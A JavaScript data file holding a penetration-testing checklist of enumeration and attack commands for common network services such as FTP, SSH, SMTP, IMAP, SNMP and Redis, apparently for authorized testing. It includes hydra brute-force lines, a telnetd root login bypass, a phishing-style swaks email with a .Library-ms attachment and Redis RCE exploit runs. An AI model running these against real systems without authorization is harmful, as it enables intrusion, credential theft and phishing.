checklist["protocol_general"] = [
    {
        chapter: "1. FTP (21)",
        checks: [
            {
                title: "FTP - Enumeration & anonymous login",
                description: "Fingerprint the FTP service, test anonymous login and download everything that is readable.",
                code: `# Reference:
https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-ftp/index.html?highlight=PENTESTING%20FTP#21---pentesting-ftp

# 1. Banner/version + all ftp-* scripts (ftp-anon = anonymous login)
nmap -sC -sV -p 21 {{RHOST}} --script=ftp*
nc -vn {{RHOST}} 21

# 2. Try to log in anonymously; common combinations (user : password):
# anonymous : anonymous
# _anonymous :
# _ftp : ftp

ftp {{RHOST}}
> anonymous
> anonymous
> ls -a # list all files (even hidden)
> binary # set transmission to binary instead of ascii
> ascii # set transmission to ascii instead of binary

# 3. Once logged in, look for:
# - Sensitive files (credentials, configs, backups, keys)
# - Whether the FTP root is the webroot (upload a webshell?)
# - Paths/filenames you can reuse with another vulnerability, e.g. an LFI

# 4. Many files? Mirror everything (2nd line if passive mode fails)
wget -m ftp://anonymous:anonymous@{{RHOST}}
wget -m --no-passive ftp://anonymous:anonymous@{{RHOST}}
`,
                code_language: synt_bash,
            },
            {
                title: "FTP - Bruteforce (hydra)",
                description: "Bruteforce FTP logins with hydra using a user list and a password wordlist.",
                code: `# Note: base your wordlists on names/words from the website

# 1. Bruteforce FTP (2nd line: lowercase usernames)
# Note: -e nsr = empty password, password = username, reversed
hydra -L users.txt -P /usr/share/wordlists/fasttrack.txt -e nsr {{RHOST}} ftp
hydra -L <(tr A-Z a-z < users.txt) -P /usr/share/wordlists/fasttrack.txt -e nsr {{RHOST}} ftp`,
                code_language: synt_bash,
            },
        ]
    },
    {
        chapter: "2. SSH (22)",
        checks: [
            {
                title: "SSH - Enumeration",
                description: "Audit the SSH configuration, grab the banner/version and enumerate valid usernames.",
                code: `# Reference: https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-ssh.html?highlight=pentesting%20ssh#automated-ssh-audit
# 1. Audit algorithms, version and known CVEs with ssh-audit (https://github.com/jtesta/ssh-audit)
ssh-audit {{RHOST}}

# 2. Banner/version + all ssh-* scripts (auth methods, host keys)
nmap -sC -sV -p 22 {{RHOST}} --script=ssh*
nc -vn {{RHOST}} 22

# 3. Valid usernames (old/vulnerable OpenSSH only, Metasploit)
msf> use scanner/ssh/ssh_enumusers`
            },
            {
                title: "SSH - Bruteforce (hydra)",
                description: "Bruteforce SSH logins with hydra using a user list and a password wordlist.",
                code: `# Note: base your wordlists on names/words from the website

# 1. Bruteforce SSH; the second line retries with all usernames lowercased
# Note: -e nsr = empty password, password = username, reversed
hydra -L users.txt -P /usr/share/wordlists/fasttrack.txt -e nsr {{RHOST}} ssh
hydra -L <(tr A-Z a-z < users.txt) -P /usr/share/wordlists/fasttrack.txt -e nsr {{RHOST}} ssh`,
                code_language: synt_bash,
            },
        ]
    },
    {
        chapter: "3. Telnet (23)",
        checks: [
            {
                title: "Telnet - Authentication bypass (CVE-2026-24061)",
                description: "Test the GNU Inetutils telnetd authentication bypass that logs you in as root without a password.",
                code: `# Reference: https://hacktricks.wiki/en/network-services-pentesting/pentesting-telnet.html
# 1. CVE-2026-24061: GNU telnetd passes USER to login - '-f root' skips auth
USER='-f root' telnet -a {{RHOST}}`
            },
        ]
    },
    {
        chapter: "4. SMTP (25, 465, 587)",
        checks: [
            {
                title: "SMTP - Enumeration & user enumeration",
                description: "Grab the SMTP banner/version and enumerate valid mailbox users via VRFY and RCPT TO.",
                code: `# Reference: https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-smtp/index.html?highlight=pentesting%20smtp#hacktricks-automatic-commands
# 1. Banner/version + all smtp-* scripts (open relay, user enum)
nmap -sC -sV -p 25 {{RHOST}} --script=smtp*
nc -vn {{RHOST}} 25

# 2. Valid users: VRFY first, RCPT if VRFY is disabled
# Note: build the user list from names found on the website when possible
smtp-user-enum -M VRFY -U /usr/share/wordlists/seclists/Usernames/Names/names.txt -t {{RHOST}}
smtp-user-enum -M RCPT -U /usr/share/wordlists/seclists/Usernames/Names/names.txt -t {{RHOST}}`
            },
            {
                title: "SMTP - Send e-mail with attachment (swaks)",
                description: "Send a (phishing) e-mail with an attachment through the target SMTP server using swaks.",
                code: `# 1. Mail with an attachment (e.g. .Library-ms), no authentication
swaks --to RECIEVER@example.com --from SENDER@example.com --attach @config.Library-ms --server {{RHOST}} --body "Please checkout this document" --header "Subject: Urgent Configuration Setup"

# 2. Same, authenticated (-ap prompts for the password)
swaks --to RECIEVER@example.com --from SENDER@example.com -ap --attach @config.Library-ms --server {{RHOST}} --body "Please checkout this document" --header "Subject: Urgent Configuration Setup"
`,
                code_language: synt_bash,
            },
        ]
    },
    {
        chapter: "5. POP3 (110, 995)",
        checks: [
            {
                title: "POP3 - Enumeration",
                description: "Grab the POP3 banner/version and list the server capabilities.",
                code: `# Reference: https://hackviser.com/tactics/pentesting/services/pop3
# 1. Grab the banner/version and run all pop3-* NSE scripts
nmap -sC -sV -p 110 {{RHOST}} --script=pop3*
nc -vn {{RHOST}} 110

# 2. Connect and list the capabilities (auth mechanisms, STLS)
telnet {{RHOST}} 110 # plain
CAPA`
            },
            {
                title: "POP3 - Bruteforce (hydra)",
                description: "Bruteforce POP3/POP3S logins with hydra using a user list and a password wordlist.",
                code: `# Note: base your wordlists on names/words from the website

# 1. Bruteforce POP3 (2nd line: lowercase usernames)
# Note: -e snr = password = username, empty password, reversed
hydra -L users.txt -P /usr/share/wordlists/fasttrack.txt -e snr {{RHOST}} pop3
hydra -L <(tr A-Z a-z < users.txt) -P /usr/share/wordlists/fasttrack.txt -e snr {{RHOST}} pop3

# 2. Bruteforce POP3S (SSL/TLS, port 995)
hydra -L users.txt -P /usr/share/wordlists/fasttrack.txt -e snr {{RHOST}} pop3s
hydra -L <(tr A-Z a-z < users.txt) -P /usr/share/wordlists/fasttrack.txt -e snr {{RHOST}} pop3s`,
                code_language: synt_bash,
            },
            {
                title: "POP3 - Read mailboxes",
                description: "Log in to POP3 with valid credentials and read the mails (look for credentials and internal info).",
                code: `# 1a. Connect over plaintext POP3 (port 110) and log in
telnet {{RHOST}} 110
USER <username>
PASS <password>

# 1b. Or POP3S (port 995) with openssl, then USER/PASS
openssl s_client -connect {{RHOST}}:995 -crlf -quiet

# 2. Once authenticated, list and read the messages
# List messages
LIST

# Message count and total size
STAT

# Unique IDs of the messages
UIDL

# Retrieve a specific message by its number
RETR 1  # Retrieve first email
RETR 2  # Second email

QUIT`,
                code_language: synt_bash,
            },
        ]
    },
    {
        chapter: "6. IDENT (113)",
        checks: [
            {
                title: "IDENT - Enumerate service owners (usernames)",
                description: "Use the ident service to reveal which local user runs each listening service, giving you valid usernames.",
                code: `# Reference: https://blog.1nf1n1ty.team/hacktricks/network-services-pentesting/113-pentesting-ident
# Note: with ident (113) open, nmap -sC (auth-owners) asks ident
#       "which user owns the process listening on port X?" for every open port.
#       The answer is shown as |_auth-owners: <username> under each port.

# 1. Default scripts (includes auth-owners)
nmap -sC {{RHOST}}

# Example output (auth-owners reveals the users root, nobody and eleanor)
Starting Nmap 7.98 ( https://nmap.org ) at 2026-01-28 11:55 +0100
Nmap scan report for 192.168.204.60
Host is up (0.021s latency).
Not shown: 994 filtered tcp ports (no-response)
PORT      STATE  SERVICE
22/tcp    open   ssh
|_auth-owners: root # USER root on system
| ssh-hostkey:
|   2048 75:...
113/tcp   open   ident
|_auth-owners: nobody # USER nobody on system
8080/tcp  open   http-proxy
|_http-title: Redmine
| http-robots.txt: 10 disallowed entries
| /projects/test/....
10000/tcp open   snet-sensor-mgmt
|_auth-owners: eleanor # USER eleanor on system

# 2. Add the usernames to users.txt; SSH open? Bruteforce them
`
            }
        ]
    },
    {
        chapter: "7. IMAP (143, 993)",
        checks: [
            {
                title: "IMAP - Enumeration",
                description: "Grab the IMAP banner/version and list the server capabilities.",
                code: `# Reference: https://hackviser.com/tactics/pentesting/services/imap
# 1. Grab the banner/version and run all imap-* NSE scripts
nmap -sC -sV -p 143 {{RHOST}} --script=imap*
nc -vn {{RHOST}} 143

# 2. Connect and list the capabilities (auth mechanisms, STARTTLS)
telnet {{RHOST}} 143 # plain
a1 CAPABILITY`
            },
            {
                title: "IMAP - Bruteforce (hydra)",
                description: "Bruteforce IMAP/IMAPS logins with hydra using a user list and a password wordlist.",
                code: `# 1. Bruteforce IMAP (2nd line: lowercase usernames)
# Note: -e nsr = empty password, password = username, reversed
hydra -L users.txt -P /usr/share/wordlists/fasttrack.txt -e nsr {{RHOST}} imap
hydra -L <(tr A-Z a-z < users.txt) -P /usr/share/wordlists/fasttrack.txt -e nsr {{RHOST}} imap

# 2. Bruteforce IMAPS (SSL/TLS, port 993)
hydra -L users.txt -P /usr/share/wordlists/fasttrack.txt -e nsr {{RHOST}} imaps
hydra -L <(tr A-Z a-z < users.txt) -P /usr/share/wordlists/fasttrack.txt -e nsr {{RHOST}} imaps`,
                code_language: synt_bash,
            },
            {
                title: "IMAP - Read mailboxes",
                description: "Log in to IMAP with valid credentials and read the mails (look for credentials and internal info).",
                code: ``,
                code_language: synt_bash,
                command_list: [
                    {
                        "description": "curl (IMAP / IMAPS)",
                        "command": `# 1. List the mailboxes of the user
curl -u {{USERNAME}}:{{PASSWORD}} imap://{{RHOST}}/

# 2. Read the first e-mail in the INBOX (increase the number for the next mails)
curl -u {{USERNAME}}:{{PASSWORD}} imap://{{RHOST}}/INBOX -X "FETCH 1 BODY[]"

# 3. Same over IMAPS (port 993); --insecure accepts a self-signed certificate
curl -u username:password imaps://target.com/ --insecure`
                    },
                    {
                        "description": "telnet (manual IMAP session)",
                        "command": `# 1. Connect to the IMAP server (plaintext, port 143)
telnet {{RHOST}} 143

# 2. Log in, list the mailboxes, open INBOX, read the first mail and log out
a1 LOGIN username password
a2 LIST "" "*"
a3 SELECT INBOX
a4 FETCH 1 BODY[]
a5 LOGOUT`
                    },
                ]
            },
        ]
    },
    {
        chapter: "8. SNMP (161/udp)",
        checks: [
            {
                title: "SNMP - Enumeration",
                description: "Walk the SNMP tree with a (default) community string to dump users, processes, software and network info.",
                code: ``,
                code_language: synt_bash,
                command_list: [
                    {
                        "description": "snmpwalk",
                        "command": `# Reference: https://hackviser.com/tactics/pentesting/services/snmp
# 1. Walk the full tree with the 'public' community string (SNMP v1)
snmpwalk -v1 -c public {{RHOST}}

# 2. v2c with hex shown as ASCII (recommended)
snmpwalk -v2c -c public {{RHOST}} -Oa

# Note: most common community strings to try with -c
public
private
manager
security

# Note: SNMP versions to try with -v
v1
v2
v2c
v3

# 3. nsExtendObjects (may leak commands, paths, credentials)
snmpwalk -v 2c -c public {{RHOST}} nsExtendObjects`
                    },
                    {
                        "description": "snmp-check",
                        "command": `# 1. Enumerate the host with snmp-check using the 'public' community string
snmp-check -t {{RHOST}} -c public

# 2. Without -c, snmp-check falls back to the default community string 'public'
snmp-check -t {{RHOST}}

# Note: in the output, look for:
# - user accounts/ passwords
# - installed software (versions)
# - network configuration (interfaces, routes, open ports)`
                    },
                ]
            },
        ]
    },
    {
        chapter: "9. VNC (5900)",
        checks: [
            {
                title: "VNC - Enumeration & login",
                description: "Fingerprint the VNC service, check for an authentication bypass and connect with default or found passwords.",
                code: `# Reference: https://www.emmanuelsolis.com/oscp.html
# 1. Grab the version/security types and test for the VNC authentication bypass
nmap -p 5900 --script vnc-info,vnc-auth-bypass {{RHOST}}

# 2. Connect with vncviewer (or TigerVNC); you are prompted for the password
vncviewer {{RHOST}}:5900

# 3. Connect using a VNC password file (e.g. one found on the target)
vncviewer -passwd /path/to/passwordfile {{RHOST}}:5900

# Note: common default passwords:
No Password
vnc
1234
`
            },
            {
                title: "VNC - Bruteforce (hydra)",
                description: "Bruteforce VNC passwords with hydra using a password wordlist.",
                code: `# Reference: https://www.emmanuelsolis.com/oscp.html
# 1. Bruteforce VNC; the second line retries with all usernames lowercased
# Note: -e nsr = empty password, password = username, reversed
hydra -L users.txt -P /usr/share/wordlists/fasttrack.txt -e nsr {{RHOST}} vnc
hydra -L <(tr A-Z a-z < users.txt) -P /usr/share/wordlists/fasttrack.txt -e nsr {{RHOST}} vnc`
            },
        ]
    },
    {
        chapter: "10. Redis (6379)",
        checks: [
            {
                title: "Redis - Enumeration & exploitation",
                description: "Fingerprint Redis, check whether it allows unauthenticated access and look for RCE paths.",
                code: ``,
                command_list: [
                    {
                        "description": "Enumeration",
                        "command": `# Reference: https://www.emmanuelsolis.com/oscp.html
# 1. Grab server info and test the redis-rce NSE script
nmap -p 6379 --script "redis-info,redis-rce" {{RHOST}}

# 2. Connect; 'info' works without AUTH = no authentication
redis-cli -h {{RHOST}} -p 6379`
                    },
                    {
                        "description": "Exploitation (RCE)",
                        "command": `# 1. Search for known Redis exploits and techniques for the identified version
searchsploit redis

# 2. Rogue master: load a malicious module and run commands
python3 redis-rogue-server.py -p 6379

# 3. Redis RCE script (replace "whoami" with your payload)
python3 redis-rce-exploit.py -h {{RHOST}} -p 6379 -c "whoami"
`
                    },
                ]
            },
            {
                title: "Redis - Bruteforce (redis-cli)",
                description: "Try passwords against a password-protected Redis server.",
                code: `# Reference: https://www.emmanuelsolis.com/oscp.html
# 1. Try a password (NOAUTH/WRONGPASS = wrong)
redis-cli -h {{RHOST}} -p 6379 -a <password_to_try>`
            },
            {
                title: "Redis - Interacting (redis-cli)",
                description: "Basic redis-cli commands to explore databases, keys and the configuration.",
                code: `# Reference: https://www.emmanuelsolis.com/oscp.html
# 1. Connect to the Redis server
redis-cli -h {{RHOST}} -p 6379

# 2. Server info (Keyspace = databases), keys, switch database
info
keys *
select <db_number> # select database number (0 by default)

# 3. Write and read a key (verifies write access)
set mykey myvalue
get mykey

# 4. Config ('dir'/'dbfilename' for file writes) - avoid 'shutdown'
config get *  # View all configuration options
shutdown      # Shutdown the Redis server`
            },
        ]
    },
    {
        chapter: "11. Unknown port",
        checks: [
            {
                title: "Unknown port - Fingerprint the service (nmap, nc)",
                description: "Identify an unknown service: fingerprint it with nmap, connect manually and try common commands.",
                code: `# Note: replace x with the port number
# 1. Fingerprint (scripts + versions), then grab the banner
nmap -sC -sV -p x {{RHOST}}
nc -vn {{RHOST}} x

# 2. Connected? Try common commands and watch the responses
help
?
ls
info`,
                code_language: synt_bash,
            },
        ]
    },
]
